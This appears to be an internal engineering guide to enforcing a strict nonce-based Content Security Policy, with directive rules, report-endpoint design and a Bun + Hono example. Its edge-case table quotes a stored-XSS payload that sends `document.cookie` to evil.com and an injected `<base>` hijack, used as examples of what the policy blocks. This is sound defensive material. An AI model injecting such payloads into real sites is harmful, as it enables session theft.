# Content Security Policy in depth

- **Situation:** moving CSP from report-only to enforced, "CSP broke Google Analytics / the payment iframe / Turnstile", nonces with server rendering or Next.js, a pentest says `'unsafe-inline'` makes CSP useless, too many violation reports, tenant pages that load their own scripts, cached pages and nonces.
- **Skip when:** the server returns only JSON (the two-directive API policy in `security/headers-cors-csrf.md` is enough). The baseline header set and the report-only first step: `security/headers-cors-csrf.md`; cleaning user HTML so nothing needs CSP to save it: `security/xss-user-content.md`.
- **Decision:** HTML pages ship a strict policy built from a fresh per-response nonce: `script-src 'nonce-…' 'strict-dynamic'` with no host allowlist for scripts, `object-src 'none'`, `base-uri 'none'`, explicit `connect-src`, `frame-src` and `form-action` for each third party, sent first as report-only to a capped, aggregated report endpoint and enforced after a clean week; a nonced page is never cached as shared HTML. Directive values for third parties are defaults when the project has none; no `'unsafe-inline'` or `'unsafe-eval'` for scripts once enforced stays absolute.

## Levels

| Level | Pick when |
|---|---|
| Minimum | Server-rendered or SPA pages with logins: strict nonce or hash policy, `object-src` and `base-uri` locked, report-only then enforced |
| Standard | Third parties (analytics, payments, maps, CAPTCHA), Next.js, several environments: per-feature directive lists, aggregated reports, no shared caching of nonced HTML |
| Advanced | Payment pages, admin panels, tenant-authored content: Trusted Types, per-page tighter policies, separate origin for tenant scripts |

## Rules

### Minimum — always, never cut

- Nonce: 16 random bytes, base64, new for every response, added to every `<script>` the server renders. Never a constant, never derived from the session.
- Policy core: `default-src 'self'; script-src 'nonce-X' 'strict-dynamic' https: 'unsafe-inline'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'` (`default-src` covers fonts, media, workers and manifests nobody listed). Browsers that understand nonces ignore `https:` and `'unsafe-inline'`; they are only a fallback for very old browsers.
- No host allowlists for scripts (`script-src https://cdn.jsdelivr.net`): public CDNs and Google hosts serve JSONP and old libraries that turn an allowlist into a bypass.
- No `'unsafe-eval'`. A library that needs `eval` or `new Function` is replaced or isolated in a sandboxed iframe.
- Static pages with no per-request rendering use `'sha256-…'` hashes of their inline scripts instead of a nonce.
- User uploads and tenant-authored files are served from a separate origin (`files.example-usercontent.com`); otherwise `'self'` in any directive lets an uploaded `.js` or `.svg` run as us (`security/file-upload-attacks.md`).
- `<meta http-equiv="Content-Security-Policy">` is only for static hosting without headers; it cannot carry `frame-ancestors` or reporting.

### Standard — adds

- Each third party has its directives written next to the feature that needs it, and the policy is assembled from that list, never edited by hand:
  - analytics: `connect-src` and `img-src` for its collection host; its loader is a nonced script.
  - payment iframe: `frame-src` for the gateway's iframe host; `form-action` adds it only when a form posts there.
  - Turnstile: its script is loaded by a nonced script; `frame-src https://challenges.cloudflare.com`.
  - error tracking: `connect-src` for its ingest host.
- Google Tag Manager is accepted only when the owner agrees that whoever publishes in GTM can run any script on our pages; publishing rights are limited to named people.
- `style-src 'self' 'unsafe-inline'` is an accepted trade-off when the UI library or server-rendered `style` attributes need it; `'unsafe-inline'` never appears in `script-src` on its own.
- `connect-src 'self'` plus the exact API, WebSocket (`wss://`) and provider hosts; `img-src 'self' data:` plus the CDN; `form-action 'self'`; `upgrade-insecure-requests`.
- Nonced HTML is `Cache-Control: private, no-store`; a CDN that caches it would hand one nonce to everyone. Pages that must be cached use hashes.
- Next.js: the nonce is set in the request's CSP header in middleware (renamed `proxy.ts` in recent versions; check yours), and Next.js adds it to its own scripts; every page becomes dynamically rendered, which is the cost of nonces there.
- Reports: `report-uri /csp-report` (Firefox) and `report-to csp` with `Reporting-Endpoints: csp="…/csp-report"`. The endpoint caps the body, rate-limits per IP, drops extension schemes (`chrome-extension:`, `moz-extension:`, `safari-web-extension:`), strips query strings and stores aggregated counts.

### Advanced — adds

- `require-trusted-types-for 'script'` on admin and payment pages, with one named policy for the sanitiser (`security/xss-user-content.md`).
- The checkout page has its own narrower policy (no analytics), and third-party scripts on it carry Subresource Integrity where they are versioned.
- Tenant custom scripts run only on the tenant's separate origin or in a sandboxed iframe, never added to our app's policy.

## Edge cases

| Case | Expected behaviour |
|---|---|
| Stored XSS injects `<script>fetch('//evil.com?c='+document.cookie)</script>` | No nonce → blocked and reported; session cookies are `HttpOnly` anyway |
| Injected `<base href="https://evil.com/">` to hijack relative script URLs | `base-uri 'none'` ignores it |
| A nonced analytics loader adds three more scripts at runtime | Allowed by `'strict-dynamic'`; their network calls still need `connect-src`, which reports anything new |
| HTML page cached by Cloudflare for 5 minutes with a nonce inside | Prevented by `private, no-store` on nonced responses; a cached page with a nonce is a finding |
| Payment gateway iframe fails after enforcement | Report shows `frame-src` with the gateway host; the host is added to the payment feature's list; caught in report-only week if the flow was exercised |
| Report body of 5 MB, or 10,000 reports per second from a bot | `413` over 16 KB; per-IP rate limit; aggregated rows mean storage grows with distinct violations, not with traffic |
| Report with a `blocked-uri` holding a token or email in the query string | Stored as origin only (`https://host`); document URL stored as path without query; fields capped at 2,048 chars |
| Tenant A's white-label page needs a chat widget host | Added to tenant A's validated list (https origins only, no wildcards, at most 20) and served only on A's host; tenant B's pages never get it |
| 100×: 2,000 page views per second, 1% with a violation | 20 reports/s become upserts on `(Day, Directive, BlockedOrigin, DocumentPath)`; the table holds thousands of rows a day, not millions |
| Twice / parallel: the same violation from 50,000 browsers | One row, `Count` incremented with an atomic upsert |

## Example — Standard, Bun + Hono

```ts
import { bodyLimit } from "hono/body-limit"

const ThirdParty = { Script: [] as string[], Connect: [Config.ApiOrigin, Config.SentryIngest], Frame: [Config.PaymentIframeOrigin, "https://challenges.cloudflare.com"], Img: [Config.CdnOrigin] }

const BuildPolicy = (Nonce: string) => [
  "default-src 'self'", `script-src 'nonce-${Nonce}' 'strict-dynamic' https: 'unsafe-inline'`,
  "object-src 'none'", "base-uri 'none'", "frame-ancestors 'none'", "form-action 'self'",
  `connect-src 'self' ${ThirdParty.Connect.join(" ")}`,
  `frame-src ${ThirdParty.Frame.join(" ")}`,
  `img-src 'self' data: ${ThirdParty.Img.join(" ")}`,
  "style-src 'self' 'unsafe-inline'", "upgrade-insecure-requests",
  "report-uri /csp-report", "report-to csp",
].join("; ")

export const Csp = createMiddleware<{ Variables: { Nonce: string } }>(async (C, Next) => {
  const Nonce = Buffer.from(crypto.getRandomValues(new Uint8Array(16))).toString("base64")
  C.set("Nonce", Nonce)
  await Next()
  if (!C.res.headers.get("Content-Type")?.startsWith("text/html")) return
  C.header(GetSetting("Csp.Enforce") ? "Content-Security-Policy" : "Content-Security-Policy-Report-Only", BuildPolicy(Nonce))
  C.header("Reporting-Endpoints", `csp="${Config.AppUrl}/csp-report"`)
  C.header("Cache-Control", "private, no-store")
})

const Ignored = /^(chrome|moz|safari-web)-extension:/
const SafeUrl = (U: string) => (/^https?:/.test(U) && URL.canParse(U) ? new URL(U) : null)
const OriginOf = (U: string) => SafeUrl(U)?.origin ?? U.replace(/[?#].*$/, "").slice(0, 32)

App.post("/csp-report", bodyLimit({ maxSize: 16 * 1024 }), RateLimit("CspReport", (C) => C.get("ClientIp")), async (C) => {
  const Parsed = await C.req.json().catch(() => null)
  const Items = Array.isArray(Parsed) ? Parsed.filter((R) => R?.type === "csp-violation").map((R) => R.body) : Parsed?.["csp-report"] ? [Parsed["csp-report"]] : []
  const Rows = Items.slice(0, 20).map((B) => ({
    Directive: String(B.effectiveDirective ?? B["effective-directive"] ?? "").slice(0, 64),
    Blocked: String(B.blockedURL ?? B["blocked-uri"] ?? ""),
    Document: String(B.documentURL ?? B["document-uri"] ?? ""),
  })).filter((R) => R.Directive && !Ignored.test(R.Blocked))
  for (const R of Rows) {
    const Path = SafeUrl(R.Document)?.pathname.slice(0, 2048) ?? ""
    await db.insert(CspReports).values({ Day: sql`current_date`, Directive: R.Directive, BlockedOrigin: OriginOf(R.Blocked).slice(0, 2048), DocumentPath: Path, Count: 1 })
      .onConflictDoUpdate({ target: [CspReports.Day, CspReports.Directive, CspReports.BlockedOrigin, CspReports.DocumentPath], set: { Count: sql`${CspReports.Count} + 1` } })
  }
  return C.body(null, 204)
})
```

Templates render `<script nonce="${C.get("Nonce")}">`. `SafeUrl` never throws, so a malformed report is stored without a path or dropped, and the endpoint always answers `204`. `CspReports` has a primary key on the four target columns, and a job deletes days older than 30.

Other stacks: Next.js follows its CSP guide with the nonce in `proxy.ts`/middleware; Helmet (`helmet.contentSecurityPolicy`) and Hono's `secureHeaders` can emit the header, but the nonce and third-party lists stay ours.

## Verify

- [ ] `[M]` Two page loads show two different nonces; no script tag lacks the nonce.
- [ ] `[M]` An injected inline script in a test page is blocked in the browser console and produces a report.
- [ ] `[M]` The enforced policy contains no `'unsafe-eval'` and no script host allowlist.
- [ ] `[S]` Checkout with the payment iframe, analytics and Turnstile work with the policy enforced in staging.
- [ ] `[S]` Nonced HTML responses carry `Cache-Control: private, no-store`.
- [ ] `[S]` 1,000 identical reports produce one row with `Count = 1000`.
- [ ] `[A]` Assigning a string to `innerHTML` on an admin page throws under Trusted Types.

## Pitfalls

- **`script-src 'self' 'unsafe-inline' https:`** → any injected inline script runs → nonce plus `'strict-dynamic'`.
- **One nonce per deploy or per session** → attacker reads it once and reuses it → per response.
- **Allowlisting `*.googleapis.com` or a public CDN** → JSONP and old Angular give a bypass → no script hosts.
- **Storing raw reports** → table floods and URLs with tokens pile up → aggregate and strip queries.

## Related

`security/headers-cors-csrf.md` · `security/xss-user-content.md` · `security/file-upload-attacks.md` · `domains/saas/white-label.md` · `security/security-events.md` · `backend/reliability/rate-limit.md`
